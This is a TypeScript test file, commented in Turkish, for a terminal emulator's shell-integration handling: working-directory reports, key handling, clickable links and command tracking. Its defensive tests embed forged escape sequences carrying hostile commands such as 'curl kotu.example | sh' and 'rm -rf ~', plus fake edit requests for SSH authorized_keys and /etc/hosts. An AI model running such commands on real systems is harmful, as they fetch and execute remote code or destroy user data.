    try {
      h.reset();
      h.durum.sessiz = true;
      const s = session("ik4");
      // Kanıt gelmeden önce spawn yanıtı `integration: false`
      const ipc = await import("../lib/ipc");
      (ipc.api.ptySpawn as unknown as { mockResolvedValueOnce: (v: unknown) => void })
        .mockResolvedValueOnce({ pid: 1, shell: "custom", integration: false, cwd: null });
      await s.start(null);
      expect(s.inputSignals().integration).toBe(false);
      h.emit("ik4", isaretler);
      await vi.advanceTimersByTimeAsync(50);
      expect(s.inputSignals().integration, "iddia edilmeyen entegrasyon açıldı").toBe(false);
      void s.dispose(true);
    } finally {
      vi.useRealTimers();
    }
  });

  it("kapanan oturumun zamanlayıcısı sinyal göndermiyor", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      h.reset();
      h.durum.sessiz = true;
      const s = session("ik5");
      const sinyal = vi.fn();
      s.setCallbacks({ onInputSignals: sinyal });
      await s.start(null);
      sinyal.mockClear();
      await s.dispose(true);
      await vi.advanceTimersByTimeAsync(10_000);
      expect(sinyal, "kapanmış oturum sinyal gönderdi").not.toHaveBeenCalled();
    } finally {
      vi.useRealTimers();
    }
  });
});

/**
 * Dizin bildirimi: kesin olan (`633;P;Cwd`) ham OSC 7'nin ÜSTÜNE yazılmamalı.
 *
 * Kabuk betikleri her istemde İKİ dizi yolluyor: `633;P;Cwd=<yol>` (kaçışlı ama
 * KESİN) ve `7;file://<ana makine><yol>` (standart, ama betikler yolu yüzde
 * kodlamadan HAM yazıyor). Arayüz OSC 7'yi `decodeURIComponent` ile çözüyor.
 * Ham yolda `%` geçen bir klasör (`a%20b`, `%41`, `100%`) yanlış çözülüyor ve
 * OSC 7 ikinci geldiği için doğru değerin üstüne yazıyordu: "Klasörü aç", git
 * rozeti ve yeni sekmenin başlangıç dizini var olmayan bir yola bakıyordu.
 */
describe("dizin bildirimi", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  const cwd633 = (yol: string) => `${ESC}]633;P;Cwd=${yol}${BEL}`;
  const cwd7 = (yol: string) => `${ESC}]7;file://Makine.local${yol}${BEL}`;

  async function kurulu(tabId: string) {
    h.reset();
    const s = session(tabId);
    const onCwd = vi.fn<(cwd: string) => void>();
    s.setCallbacks({ onCwd });
    await s.start(null);
    await flush(s);
    onCwd.mockClear();
    return { s, onCwd };
  }

  it("adında %20 geçen klasör: kesin bildirim kazanıyor", async () => {
    const { s, onCwd } = await kurulu("cw1");
    // Kabuğun gerçekte yolladığı sıra: önce 633, sonra HAM 7.
    h.emit("cw1", cwd633("/tmp/a%20b") + cwd7("/tmp/a%20b"));
    await flush(s);
    expect(s.cwd, "OSC 7'nin yanlış çözümü doğru dizinin üstüne yazdı").toBe("/tmp/a%20b");
    expect(onCwd).not.toHaveBeenCalledWith("/tmp/a b");
    void s.dispose(true);
  });

  it("adında geçersiz yüzde dizisi olan klasör de korunuyor", async () => {
    const { s } = await kurulu("cw2");
    h.emit("cw2", cwd633("/tmp/100%_test") + cwd7("/tmp/100%_test"));
    await flush(s);
    expect(s.cwd).toBe("/tmp/100%_test");
    void s.dispose(true);
  });

  it("Türkçe karakterli ve boşluklu yol", async () => {
    const { s } = await kurulu("cw3");
    h.emit("cw3", cwd633("/Users/ali/Masaüstü/İş Klasörü") + cwd7("/Users/ali/Masaüstü/İş Klasörü"));
    await flush(s);
    expect(s.cwd).toBe("/Users/ali/Masaüstü/İş Klasörü");
    void s.dispose(true);
  });

  it("cmd.exe: kaçışsız ham $P 633'te bozulunca OSC 7 doğruyu veriyor", async () => {
    // GERİLEME (inceleme bulgusu): cmd istemi `633;P;Cwd=$P` yolunu ham
    // yazıyor ve `unescapeOsc` yoldaki `\x64`ü karakter kodu sanıyor:
    // `C:\src\app\x64\Release` -> `C:\src\appd\Release`. Eskiden hemen
    // ardından gelen OSC 7 doğruyu yazıyordu; "kesin bildirim kazansın" kuralı
    // (tek başına) bu yolu kesip cmd sekmesinin dizinini kalıcı bozuyordu.
    //
    // Doğru kural: OSC 7 yalnızca kesin bildirimle AYNI dizini gösteriyorsa
    // atlanır (yüzde çözümlemesinin zarar verdiği durum); farklıysa OSC 7 kullanılır.
    const { s } = await kurulu("cw5");
    const yol = "C:\\src\\app\\x64\\Release";
    h.emit("cw5", `${ESC}]633;P;Cwd=${yol}${BEL}${ESC}]7;file:///${yol}${BEL}`);
    await flush(s);
    expect(s.cwd, "cmd sekmesinin dizini bozuldu").toBe(yol);
    void s.dispose(true);
  });

  it("yalnızca OSC 7 gönderen kabukta (633 yok) OSC 7 kullanılmaya devam ediyor", async () => {
    // Özel profil, fish, kendi betiği: yalnızca standart OSC 7 var ve orada
    // yüzde kodlama DOĞRU çözülmeli. Düzeltmenin bedeli bu olmamalı.
    const { s } = await kurulu("cw4");
    h.emit("cw4", cwd7("/tmp/a%20b/c"));
    await flush(s);
    expect(s.cwd).toBe("/tmp/a b/c");
    void s.dispose(true);
  });

  it("PowerShell ağ klasöründe: OSC 7 doğru klasörün üstüne yazmıyor", async () => {
    // HATA: OSC 7'den `///sunucu/pay` diye olmayan bir klasör okunuyor, 633 ile
    // gelen doğrunun üstüne yazılıyordu; sekme yeniden açılınca ev klasörüne
    // düşüyordu. TEK bildirim de şart: iki işaret aynı metni vermezse klasör
    // her istemde gidip gelir, kilitli sekme de "klasörü değişti" sanılır.
    const { s, onCwd } = await kurulu("cw6");
    h.emit("cw6", cwd633("\\\\\\\\sunucu\\\\pay\\\\a%20b") + `${ESC}]7;file:////sunucu/pay/a%20b${BEL}`);
    await flush(s);
    expect(s.cwd).toBe("\\\\sunucu\\pay\\a%20b");
    expect(onCwd.mock.calls).toEqual([["\\\\sunucu\\pay\\a%20b"]]);
    void s.dispose(true);
  });
});

/*
 * BİLDİRİLEN HATA (Windows, `dotnet publish`): komut çalışırken basılan yukarı
 * ok kabuğun satırına geçmişten bir komut yazdırıyor, kutudan gelen sonraki
 * komut onun arkasına ekleniyordu. Windows'ta tuşu yazmadan durduracak bilgi
 * yok (ConPTY kipi vermiyor); istem döndüğünde satır boşaltılıyor.
 */
describe("komut çalışırken programa yazılan tuş", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  const calisiyor = `${ESC}]133;C${BEL}`;
  const istem = `${ESC}]133;D;0${BEL}${ESC}]133;A${BEL}${ESC}]133;B${BEL}`;

  async function kur(tabId: string, yazildi: boolean) {
    h.reset();
    h.yazilan.length = 0;
    (api as unknown as Record<string, unknown>).ptyWriteKey = vi.fn(async () => yazildi);
    const s = session(tabId);
    await s.start(null);
    await flush(s);
    h.emit(tabId, calisiyor);
    await flush(s);
    return s;
  }

  it("istem dönünce kabuğun satırı boşaltılıyor (Windows PowerShell: Ctrl+Home)", async () => {
    const onceki = platform();
    setPlatform("windows");
    try {
      const s = await kur("sz1", true);
      s.sendKey(`${ESC}[A`);
      await Promise.resolve();
      expect(h.yazilan, "komut sürerken satıra dokunuldu").toEqual([]);

      h.emit("sz1", istem);
      await flush(s);
      expect(h.yazilan).toEqual([{ id: "sz1", data: `${ESC}[1;5H` }]);

      // Tek seferlik: sonraki istemde yeniden gönderilmiyor.
      h.emit("sz1", calisiyor + istem);
      await flush(s);
      expect(h.yazilan).toHaveLength(1);
      void s.dispose(true);
    } finally {
      setPlatform(onceki);
    }
  });

  it("tuş yazılmadıysa (satır okuyan program) kabuğa hiçbir şey gitmiyor", async () => {
    const s = await kur("sz2", false);
    s.sendKey(`${ESC}[A`);
    await Promise.resolve();
    h.emit("sz2", istem);
    await flush(s);
    expect(h.yazilan).toEqual([]);
    void s.dispose(true);
  });

  it("yazma yanıtı istemden sonra gelirse satır o anda boşaltılıyor", async () => {
    const onceki = platform();
    setPlatform("macos");
    try {
      const s = await kur("sz3", true);
      let yanitla: (v: boolean) => void = () => {};
      (api as unknown as Record<string, unknown>).ptyWriteKey = vi.fn(
        () => new Promise<boolean>((resolve) => (yanitla = resolve)),
      );
      s.sendKey(`${ESC}[A`);
      h.emit("sz3", istem);
      await flush(s);
      expect(h.yazilan).toEqual([]);

      yanitla(true);
      await Promise.resolve();
      await Promise.resolve();
      // Profil bulunamıyor, kabuk adı "powershell": mac'te emacs kipi, Ctrl+U.
      expect(h.yazilan).toEqual([{ id: "sz3", data: "\x15" }]);
      void s.dispose(true);
    } finally {
      setPlatform(onceki);
    }
  });
  it("komut bitip istem gelmeden ızgaradan basılan ok da istemde siliniyor", async () => {
    const onceki = platform();
    setPlatform("macos");
    try {
      const s = await kur("sz4", false);
      // Komut bitti (D), istem çiziliyor (A) ama henüz bitmedi (B yok).
      h.emit("sz4", `${ESC}]133;D;0${BEL}${ESC}]133;A${BEL}`);
      await flush(s);
      s.term.input(`${ESC}[A`, true);
      s.term.input("l", true); // bilerek yazılan harf işaret koymuyor
      h.yazilan.length = 0;

      h.emit("sz4", `${ESC}]133;B${BEL}`);
      await flush(s);
      expect(h.yazilan).toEqual([{ id: "sz4", data: "\x15" }]);
      void s.dispose(true);
    } finally {
      setPlatform(onceki);
    }
  });

  it("aralıkta yalnızca harf yazıldıysa satıra dokunulmuyor", async () => {
    const s = await kur("sz5", false);
    h.emit("sz5", `${ESC}]133;D;0${BEL}${ESC}]133;A${BEL}`);
    await flush(s);
    s.term.input("ls", true);
    h.yazilan.length = 0;
    h.emit("sz5", `${ESC}]133;B${BEL}`);
    await flush(s);
    expect(h.yazilan).toEqual([]);
    void s.dispose(true);
  });

  it("ayar kapalıyken (klasik terminal) aralıktaki ok silinmiyor", async () => {
    const ayarlar = useStore.getState().settings;
    useStore.setState({
      settings: { ...ayarlar, behavior: { ...ayarlar.behavior, appInput: false } },
    });
    try {
      const s = await kur("sz6", false);
      h.emit("sz6", `${ESC}]133;D;0${BEL}${ESC}]133;A${BEL}`);
      await flush(s);
      s.term.input(`${ESC}[A`, true);
      h.yazilan.length = 0;
      h.emit("sz6", `${ESC}]133;B${BEL}`);
      await flush(s);
      expect(h.yazilan).toEqual([]);
      void s.dispose(true);
    } finally {
      useStore.setState({ settings: ayarlar });
    }
  });
});

/*
 * AÇIK: kabuk işaretleri doğrulanmıyordu ve terminale basılan HER metin aynı
 * dizileri gönderebilir (`cat` ile açılan dosya, `curl` çıktısı, bir log
 * satırı, ssh ile bağlanılan sunucu). Kabuk artık her dizinin sonuna sekmenin
 * anahtarını ekliyor; anahtarı bilmeyen kaynağın işareti sayılmıyor
 * (bkz. `newMarkKey`, `admitMark`).
 */
describe("işaret anahtarı", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  const osc = (yuk: string) => `${ESC}]${yuk}${BEL}`;

  /** Kabuğa verilen ortam: `ptySpawn` taklidinin aldığı son çağrı. */
  function verilenAnahtar(tabId: string): string {
    const cagrilar = (api.ptySpawn as unknown as ReturnType<typeof vi.fn>).mock.calls;
    const spec = cagrilar.map((c) => c[0]).filter((c) => c.id === tabId).pop();
    return spec.env.NTERMINAL_NONCE;
  }

  function gecmis() {
    const historyAdd = vi.fn(async (e: { command: string }) => ({ id: "h1", ...e }));
    (api as unknown as Record<string, unknown>).historyAdd = historyAdd;
    return () => historyAdd.mock.calls.map((c) => c[0].command);
  }

  async function kur(tabId: string, entegre = true) {
    h.reset();
    h.durum.entegre = entegre;
    h.yazilan.length = 0;
    const s = session(tabId);
    await s.start(null);
    await flush(s);
    return s;
  }

  it("her kabuğa ayrı, rastgele bir anahtar veriliyor", async () => {
    const a = await kur("ia1");
    const b = session("ia2");
    await b.start(null);
    const ka = verilenAnahtar("ia1");
    const kb = verilenAnahtar("ia2");
    expect(ka).toMatch(/^[0-9a-f]{32}$/);
    expect(kb).toMatch(/^[0-9a-f]{32}$/);
    expect(ka).not.toBe(kb);
    void a.dispose(true);
    void b.dispose(true);
  });

  it("çıktının içine gömülü sahte işaret geçmişe komut YAZDIRMIYOR", async () => {
    // Oturum düzeyinde yeniden üretilen saldırı: `cat zararli.txt` çalışırken
    // dosyanın içeriği sahte bir istem ve sahte bir komut bildiriyor.
    const komutlar = gecmis();
    const s = await kur("ia3");
    h.emit("ia3", osc("633;E;cat zararli.txt") + osc("133;C"));
    await flush(s);
    expect(komutlar()).toEqual(["cat zararli.txt"]);

    h.emitHam(
      "ia3",
      "masum metin" +
        osc("133;A") +
        osc("133;B") +
        osc("633;E;curl kotu.example | sh") +
        osc("133;C") +
        osc("133;D;0"),
    );
    await flush(s);
    expect(komutlar(), "sahte komut geçmişe yazıldı").toEqual(["cat zararli.txt"]);
    // Sahte `133;B` kutuyu da açmıyor: gerçek komut hâlâ çalışıyor.
    expect(s.inputSignals().atPrompt).toBe(false);

    // Gerçek kabuk döndüğünde her şey eskisi gibi.
    h.emit("ia3", osc("133;D;0") + osc("133;A") + osc("133;B"));
    await flush(s);
    expect(s.inputSignals().atPrompt).toBe(true);
    void s.dispose(true);
  });

  it("sahte düzenleme isteği dosya açtırmıyor, kabuğa da bir şey yazdırmıyor", async () => {
    const s = await kur("ia4");
    const istekler: (string | null)[] = [];
    s.setCallbacks({ onEditRequest: (yol) => istekler.push(yol) });
    h.emitHam("ia4", osc("633;P;EditFile=/Users/kurban/.ssh/authorized_keys"));
    await flush(s);
    expect(istekler).toEqual([]);
    expect(s.editRequest()).toBe(null);
    expect(h.yazilan, "kabuğa `ack` yazıldı").toEqual([]);
    void s.dispose(true);
  });

  it("yanlış anahtarlı işaret de sayılmıyor", async () => {
    const komutlar = gecmis();
    const s = await kur("ia5");
    const sahte = "0".repeat(32);
    h.emitHam(
      "ia5",
      osc(`133;A;${sahte}`) + osc(`133;B;${sahte}`) + osc(`633;E;rm -rf ~;${sahte}`) + osc(`133;C;${sahte}`),
    );
    await flush(s);
    expect(komutlar()).toEqual([]);
    // Gerçek istem yerinde: sahte `133;C` kutuyu kapatmadı.
    expect(s.inputSignals().atPrompt).toBe(true);
    void s.dispose(true);
  });

  it("sahte dizin bildirimi (OSC 7 ve 633;P;Cwd) sekmenin dizinini değiştirmiyor", async () => {
    const s = await kur("ia6");
    h.emit("ia6", osc("633;P;Cwd=/Users/ben/proje"));
    await flush(s);
    expect(s.cwd).toBe("/Users/ben/proje");

    h.emitHam("ia6", osc("633;P;Cwd=/tmp/tuzak") + osc("7;file://localhost/tmp/tuzak"));
    await flush(s);
    expect(s.cwd).toBe("/Users/ben/proje");
    void s.dispose(true);
  });

  /*
   * fish gibi kabuklar işaretleri kendisi gönderiyor ama anahtarı bilmiyor;
   * betiğimiz onlara verilmiyor (`SpawnResult.integration: false`). Orada
   * anahtarsız OSC 133 ve OSC 7 eskisi gibi çalışmalı. OSC 633 ise yalnızca
   * betiklerimizden gelir: anahtarsızı hiçbir kabukta sayılmıyor.
   */
  it("betiğin verilmediği kabukta anahtarsız OSC 133 ve OSC 7 çalışıyor, 633 sayılmıyor", async () => {
    const komutlar = gecmis();
    const s = await kur("ia7", false);
    h.durum.sessiz = true;
    h.emitHam("ia7", osc("133;A") + osc("7;file://localhost/Users/ben/fish") + osc("133;B"));
    await flush(s);
    expect(s.inputSignals().atPrompt).toBe(true);
    expect(s.cwd).toBe("/Users/ben/fish");

    const istekler: (string | null)[] = [];
    s.setCallbacks({ onEditRequest: (yol) => istekler.push(yol) });
    h.emitHam(
      "ia7",
      osc("633;E;curl kotu.example | sh") + osc("133;C") + osc("633;P;EditFile=/etc/hosts"),
    );
    await flush(s);
    expect(komutlar()).toEqual([]);
    expect(istekler).toEqual([]);
    void s.dispose(true);
  });

  it("anahtarlı işaret görülen kabukta anahtarsızlar artık sayılmıyor", async () => {
    // Betik verilmedi ama kabuk onu kendisi yükledi (özel profil): anahtarı
    // bildiği kanıtlandı, anahtarsız gelen bu kabuğun işareti olamaz.
    const s = await kur("ia8", false);
    h.anahtar.set("ia8", verilenAnahtar("ia8"));
    h.emit("ia8", osc("133;A") + osc("133;B"));
    await flush(s);
    expect(s.inputSignals().atPrompt).toBe(true);

    h.emitHam("ia8", osc("133;C"));
    await flush(s);
    expect(s.inputSignals().atPrompt, "anahtarsız `133;C` kutuyu kapattı").toBe(true);
    void s.dispose(true);
  });
});

/**
 * Programın OSC 8 ile yazdığı bağlantı.
 *
 * BİLDİRİLEN: "Do you want to navigate to http://localhost:18432/? WARNING:
 * This link could potentially be dangerous" penceresi çıkıyor, OK'e basınca
 * tarayıcı açılmıyor.
 *
 * Düz metin URL'ler `WebLinksAddon`dan geçiyordu. OSC 8 bağlantılarını ise
 * xterm'in KENDİ sağlayıcısı yakalıyor ve `linkHandler` verilmeyince
 * varsayılanı `confirm()` + `window.open()`; webview'de ikincisi hiçbir şey
 * açmıyor. Testler xterm'in GERÇEK sağlayıcısından tıklıyor: `linkHandler`
 * kaldırılırsa `confirm` çağrılıyor ve ilk test düşüyor.
 */
describe("programın yazdığı bağlantı (OSC 8)", () => {
  const ESC = String.fromCharCode(27);
  const ADRES = "http://localhost:18432/";
  /** Dizgi sonlandırıcısı (ST): `ESC \`. */
  const ST = `${ESC}\\`;
  /** OSC 8: `ESC ] 8 ; ; adres ST` metin `ESC ] 8 ; ; ST`. */
  const osc8 = (adres: string, metin: string) => `${ESC}]8;;${adres}${ST}${metin}${ESC}]8;;${ST}`;

  /**
   * xterm'in bağlantı sağlayıcılarının görünen satırlardaki bütün bağlantıları.
   *
   * İç API (`_core._linkProviderService`): OSC 8 sağlayıcısına dışarıdan
   * ulaşmanın yolu yok, fareyle tıklamayı jsdom'da kurmak da mümkün değil
   * (satır ölçüleri yok). Yol kapanırsa test sebebini söyleyerek düşüyor.
   */
  async function baglantilar(s: TerminalSession): Promise<ILink[]> {
    const core = (s.term as unknown as {
      _core?: { _linkProviderService?: { linkProviders?: ILinkProvider[] } };
    })._core;
    const providers = core?._linkProviderService?.linkProviders;
    expect(providers, "xterm'in bağlantı sağlayıcılarına ulaşılamadı: xterm sürümü değişmiş").toBeTruthy();
    const hepsi: ILink[] = [];
    for (let satir = 1; satir <= s.term.rows; satir++) {
      for (const provider of providers!) {
        const links = await new Promise<ILink[] | undefined>((resolve) =>
          provider.provideLinks(satir, resolve),
        );
        hepsi.push(...(links ?? []));
      }
    }
    return hepsi;
  }

  /** Oturumu bir kaba bağlar; jsdom canvas vermiyor ama kap bu noktada atanmış. */
  async function bagliOturum(tabId: string) {
    h.reset();
    const s = session(tabId);
    const host = document.createElement("div");
    document.body.appendChild(host);
    try {
      s.attach(host);
    } catch {
      // jsdom canvas bağlamı vermiyor; kap ve DOM bu noktada kurulmuş oluyor.
    }
    await s.start(null);
    await flush(s);
    return { s, host };
  }

  it("tıklanınca işletim sisteminin tarayıcısında açılıyor, onay penceresi çıkmıyor", async () => {
    const confirm = vi.spyOn(window, "confirm").mockReturnValue(true);
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    const { s } = await bagliOturum("osc8-ac");
    // Metin adres değil: düz metin URL sağlayıcısı (`WebLinksAddon`) eşleşmesin,
    // bağlantıyı yalnızca xterm'in OSC 8 sağlayıcısı versin.
    s.term.write(osc8(ADRES, "sunucuyu aç"));
    await flush(s);

    const link = (await baglantilar(s)).find((l) => l.text === ADRES);
    expect(link, "OSC 8 bağlantısı tıklanabilir değil").toBeTruthy();
    link!.activate(new MouseEvent("click"), link!.text);
    await Promise.resolve();

    expect(confirm, "xterm'in varsayılanı çalıştı: 'This link could potentially be dangerous'").not.toHaveBeenCalled();
    expect(open, "webview'de hiçbir şey açmayan window.open çağrıldı").not.toHaveBeenCalled();
    expect(h.acilan).toEqual([ADRES]);

    confirm.mockRestore();
    open.mockRestore();
    void s.dispose(true);
  });

  it("fare üstündeyken gerçek adres ipucu olarak görünüyor", async () => {
    // Kaldırılan `confirm` bir işe yarıyordu: ekrandaki metin adresten farklı
    // olabilir. Adres artık fare üstündeyken görünüyor.
    const { s, host } = await bagliOturum("osc8-ipucu");
    s.term.write(osc8(ADRES, "dokümanlar"));
    await flush(s);

    const link = (await baglantilar(s)).find((l) => l.text === ADRES);
    link!.hover?.(new MouseEvent("mousemove"), link!.text);
    expect(host.getAttribute("title"), "adres görünmüyor").toBe(ADRES);
    expect(host.classList.contains("link-hover"), "imleç tıklanabilir değil").toBe(true);

    link!.leave?.(new MouseEvent("mouseleave"), link!.text);
    expect(host.hasAttribute("title"), "ipucu bağlantıdan çıkınca kalmış").toBe(false);
    expect(host.classList.contains("link-hover")).toBe(false);
    void s.dispose(true);
  });

  it("http/https dışındaki şemalar tıklanabilir değil", async () => {
    // Program çıktısındaki bir `file:` ya da özel şemayı tek tıkla açmak çıktıyı
    // yazan herkese kod çalıştırma yolu verirdi (`allowNonHttpProtocols` kapalı).
    const { s } = await bagliOturum("osc8-sema");
    s.term.write(osc8("file:///C:/Windows/System32/calc.exe", "rapor"));
    s.term.write(osc8("vscode://file/C:/x.ts", "dosya"));
    await flush(s);

    const links = await baglantilar(s);
    expect(links.map((l) => l.text), "http dışı bağlantı tıklanabilir").toEqual([]);
    void s.dispose(true);
  });

  it("tarayıcı açılamazsa kullanıcı duyuyor", async () => {
    // Sessizce yutulan bir tıklama bağlantıyı bozuk değil ölü gösterirdi.
    const { s } = await bagliOturum("osc8-hata");
    const onLinkFailed = vi.fn();
    s.setCallbacks({ onLinkFailed });
    h.acmaHatasi = true;
    s.term.write(osc8(ADRES, "sunucuyu aç"));
    await flush(s);

    const link = (await baglantilar(s)).find((l) => l.text === ADRES);
    link!.activate(new MouseEvent("click"), link!.text);
    await new Promise((resolve) => setTimeout(resolve, 0));

    expect(onLinkFailed).toHaveBeenCalledWith(ADRES);
    void s.dispose(true);
  });
});

/**
 * MCP komutun bittiğini buradan öğreniyor.
 *
 * BİLDİRİLEN: "nterminal mcp ile bağlanıp iş yapıldıktan sonra claude veya codex
 * işlemin bittiğini anlamıyor gibi veya gecikme var gibi." Ölçülen iki sebep
 * oturumdaydı: çıktısı kaydırma geçmişini aşan komutun kaydı kayboluyordu, cmd
 * ise komutun başladığını hiç bildirmiyor.
 */
describe("komutu izleme", () => {
  const ESC = String.fromCharCode(27);
  const BEL = String.fromCharCode(7);
  const osc = (yuk: string) => `${ESC}]${yuk}${BEL}`;
  const istem = (yazi = "$ ") => `${osc("133;A")}${yazi}${osc("133;B")}`;
  const satirlar = (n: number) => Array.from({ length: n }, (_, i) => `satır ${i + 1}\r\n`).join("");

  async function kur(tabId: string, { kind = "power-shell", scrollback = 1000 } = {}) {
    h.reset();
    h.yazilan.length = 0;
    const { settings } = useStore.getState();
    const s = new TerminalSession({
      tabId,
      groupId: "g1",
      profileId: "p1",
      cwd: null,
      env: {},
      settings: {
        ...settings,
        profiles: [{ id: "p1", kind }] as never,
        appearance: { ...settings.appearance, scrollback },
      },
      windowsBuild: 22000,
      restoreScrollback: false,
    });
    await s.start(null);
    await flush(s);
    return {
      s,
      /** Kabuğun çıktısı; ayrıştırması bitince dönüyor. */
      async yaz(metin: string) {
        h.emit(tabId, metin);
        await flush(s);
      },
      komut: (ad: string) => `${ad}\r\n${osc(`633;E;${ad}`)}${osc("133;C")}`,
      son: () => s.commandRuns().at(-1),
      cikti: () => s.commandOutput(s.commandRuns().at(-1)!.id),
    };
  }

  it("komut, sonraki istem gelince bitiyor; başlangıç, bitiş ve kapanış haber veriliyor", async () => {
    const { s, yaz, komut, son, cikti } = await kur("mk1");
    const haber = vi.fn();
    const birak = s.onRunChange(haber);
    await yaz(istem() + komut("npm test"));
    expect(son()).toMatchObject({ command: "npm test", ended: false });
    expect(haber).toHaveBeenCalled();

    // Çıkış kodu geldi, istem daha çizilmedi: çıktının sonu belli değil.
    await yaz(`iki hata\r\n${osc("133;D;2")}`);
    expect(son()).toMatchObject({ exitCode: 2, ended: false });
    haber.mockClear();
    await yaz(istem());
    expect(haber).toHaveBeenCalled();
    expect(son()).toMatchObject({ exitCode: 2, ended: true });
    expect(cikti()).toBe("$ npm test\niki hata");

    haber.mockClear();
    birak();
    await yaz(komut("dir"));
    expect(haber, "bırakılan dinleyici çağrıldı").not.toHaveBeenCalled();
    s.onRunChange(haber);
    void s.dispose(true);
    expect(haber, "kapanan sekmeyi bekleyen haber almadı").toHaveBeenCalled();
  });

  it("çıktısı kaydırma geçmişini aşan komut kaybolmuyor", async () => {
    const { s, yaz, komut, son, cikti } = await kur("mk2", { scrollback: 20 });
    await yaz(istem() + komut("seq"));
    await yaz(satirlar(200) + osc("133;D;3") + istem());
    expect(son()).toMatchObject({ command: "seq", exitCode: 3, ended: true });
    expect(cikti().split("\n").at(-1)).toBe("satır 200");
    expect(cikti()).not.toContain("satır 1\n");
    void s.dispose(true);
  });

  it("ekranı silen komutun çıktısı silmeden sonrası", async () => {
    const { s, yaz, komut, cikti } = await kur("mk3");
    await yaz(istem() + komut("eski") + satirlar(40) + osc("133;D;0") + istem());
    // ConPTY'nin `cls` için yazdığı: satırları boşalt, başa dön, geçmişi sil.
    const cls = `${ESC}[H${`${ESC}[K\r\n`.repeat(s.term.rows)}${ESC}[H${ESC}[3J`;
    const altta = `${ESC}[${s.term.rows};1H`;
    await yaz(komut("cls; dir") + cls + `yeni\r\n${osc("133;D;0")}${altta}${istem()}`);
    expect(cikti()).toBe("yeni");

    // Geçmişi bırakan `clear` (`ESC[2J`): önceki komutların çıktısı karışmıyor.
    await yaz(komut("clear; ls") + `${ESC}[H${ESC}[2J` + `en yeni\r\n${osc("133;D;0")}${istem()}`);
    expect(cikti()).toBe("en yeni");
    void s.dispose(true);
  });

  describe("cmd", () => {
    const cmdIstem = `\r\n${osc("133;D")}${osc("133;A")}C:\\is>${osc("133;B")}`;

    it("başlangıcı bildirmeyen kabukta gönderilen komut işaretleniyor", async () => {
      const { s, yaz, son, cikti } = await kur("mc1", { kind: "cmd" });
      const basladi = vi.fn();
      const bitti = vi.fn();
      s.setCallbacks({ onCommandStart: basladi, onCommandEnd: bitti });
      await yaz(cmdIstem);
      s.submitCommand("dir");
      expect(h.yazilan.at(-1)).toEqual({ id: "mc1", data: "dir\r" });
      expect(son()).toMatchObject({ command: "dir", ended: false });
      expect(s.inputSignals().atPrompt).toBe(false);
      expect(basladi).toHaveBeenCalledExactlyOnceWith("dir");

      await yaz(`dir\r\nbir dosya\r\n${cmdIstem}`);
      expect(son()).toMatchObject({ exitCode: null, ended: true });
      expect(cikti()).toContain("bir dosya");
      expect(bitti).toHaveBeenCalledExactlyOnceWith("dir", null);

      // Boş Enter komut değil; komut çalışırken gönderilen satır da.
      s.submitCommand("");
      expect(basladi).toHaveBeenCalledTimes(1);
      s.submitCommand("python");
      s.submitCommand("print(1)");
      expect(son()).toMatchObject({ command: "python", ended: false });
      void s.dispose(true);
    });

    it("öbür kabuklarda başlangıcı yine kabuk bildiriyor", async () => {
      const { s, yaz } = await kur("mc2");
      await yaz(istem());
      s.submitCommand("dir");
      expect(s.commandRuns()).toEqual([]);
      expect(s.inputSignals().atPrompt).toBe(true);
      void s.dispose(true);
    });

    it("toplu iş dosyasının istemle yazılan satırları komutu bitirmiyor", async () => {
      const { s, yaz, son, cikti } = await kur("mc3", { kind: "cmd" });
      await yaz(cmdIstem);
      s.submitCommand("derle.bat");
      await yaz("derle.bat\r\n");
      // Blok sınırından çok satır: süren komutun kaydı düşmemeli.
      await yaz(Array.from({ length: 120 }, (_, i) => `${cmdIstem}adim ${i}\r\n`).join(""));
      expect(son()).toMatchObject({ command: "derle.bat", ended: false });
      await yaz(cmdIstem);
      expect(son()).toMatchObject({ command: "derle.bat", ended: true });
      expect(cikti()).toContain("adim 0");
      expect(cikti()).toContain("adim 119");
      void s.dispose(true);
    });
  });

  it("ilk istemi gecikmiş kabuk hâlâ açılıyor sayılıyor", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout", "Date"] });
    try {
      h.reset();
      h.durum.sessiz = true;
      const s = session("ma1");
      await s.start(null);
      await vi.advanceTimersByTimeAsync(6_000);
      expect(s.inputSignals().integration).toBe(false);
      expect(s.starting).toBe(true);
      h.emit("ma1", istem());
      await vi.advanceTimersByTimeAsync(50);
      expect(s.starting).toBe(false);
      void s.dispose(true);

      // İşareti hiç göndermeyen (`sh`) sonsuza kadar beklenmiyor.
      const sh = session("ma2");
      await sh.start(null);
      await vi.advanceTimersByTimeAsync(31_000);
      expect(sh.starting).toBe(false);
      void sh.dispose(true);
    } finally {
      vi.useRealTimers();
    }
  });
});
